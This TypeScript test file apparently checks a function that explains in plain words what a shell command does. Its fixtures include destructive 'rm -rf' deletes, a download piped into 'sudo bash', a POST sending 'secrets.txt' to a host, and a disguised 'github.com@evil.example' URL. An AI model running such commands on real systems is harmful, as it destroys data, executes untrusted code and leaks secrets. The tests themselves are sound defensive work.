import { describe, expect, test } from "bun:test";
import { commandEffects } from "./commandEffects";

const said = (command: string) => commandEffects(command).map((e) => e.text);

describe("commandEffects", () => {
  test("names what a recursive delete removes and where a download goes", () => {
    expect(said("rm -rf build && curl -sSL https://example.com/a.tgz -o a.tgz")).toEqual([
      "Deletes build with everything inside.",
      "Downloads from example.com.",
    ]);
  });

  test("a plain delete is not called recursive", () => {
    expect(said("rm -f old.log")).toEqual(["Deletes old.log."]);
    expect(said("rm -- -rf")).toEqual(["Deletes -rf."]);
  });

  test("lists three names and counts the rest", () => {
    expect(said("rm -r a b")).toEqual(["Deletes a and b with everything inside."]);
    expect(said("rm -r a b c d e")).toEqual(["Deletes a, b, c and 2 more with everything inside."]);
  });

  test("sees through wrappers, assignments, substitutions and sh -c", () => {
    for (const command of ["sudo -u root rm -rf x", "A=1 env B=2 rm -rf x", "echo $(rm -rf x)", "bash -lc 'cd /tmp && rm -rf x'", "/bin/rm -Rf x"]) {
      expect(said(command)).toEqual(["Deletes x with everything inside."]);
    }
  });

  test("a download piped into an interpreter says it may run", () => {
    expect(said("curl -fsSL https://get.example.com | sudo bash -s")).toEqual(["Downloads from get.example.com and may run what it gets."]);
    expect(said("curl -s https://example.com/x.json | jq .")).toEqual(["Downloads from example.com."]);
  });

  test("a request that carries data says it sends it", () => {
    expect(said("curl -X POST -d @secrets.txt https://example.com/in")).toEqual(["Sends data to example.com."]);
    expect(said("curl --data-binary @a https://example.com")).toEqual(["Sends data to example.com."]);
  });

  test("the host is the real one, and an unknown one is not guessed", () => {
    expect(said("curl https://github.com@evil.example/x")).toEqual(["Downloads from evil.example."]);
    expect(said("curl https://$HOST/x")).toEqual(["Downloads from the network."]);
    expect(said("curl https://a.example https://$HOST/x")).toEqual(["Downloads from a.example and another address."]);
    expect(said("curl example.com")).toEqual(["Downloads from the network."]);
  });

  test("says nothing about ordinary commands, quoted text or this computer", () => {
    for (const command of ["ls src", "echo 'rm -rf build'", "git commit -m \"rm -rf old; curl it\"", "curl http://localhost:3000/health", "curl --version", "cat > a.sh <<'E'\nrm -rf x\nE"]) {
      expect(said(command)).toEqual([]);
    }
  });
});
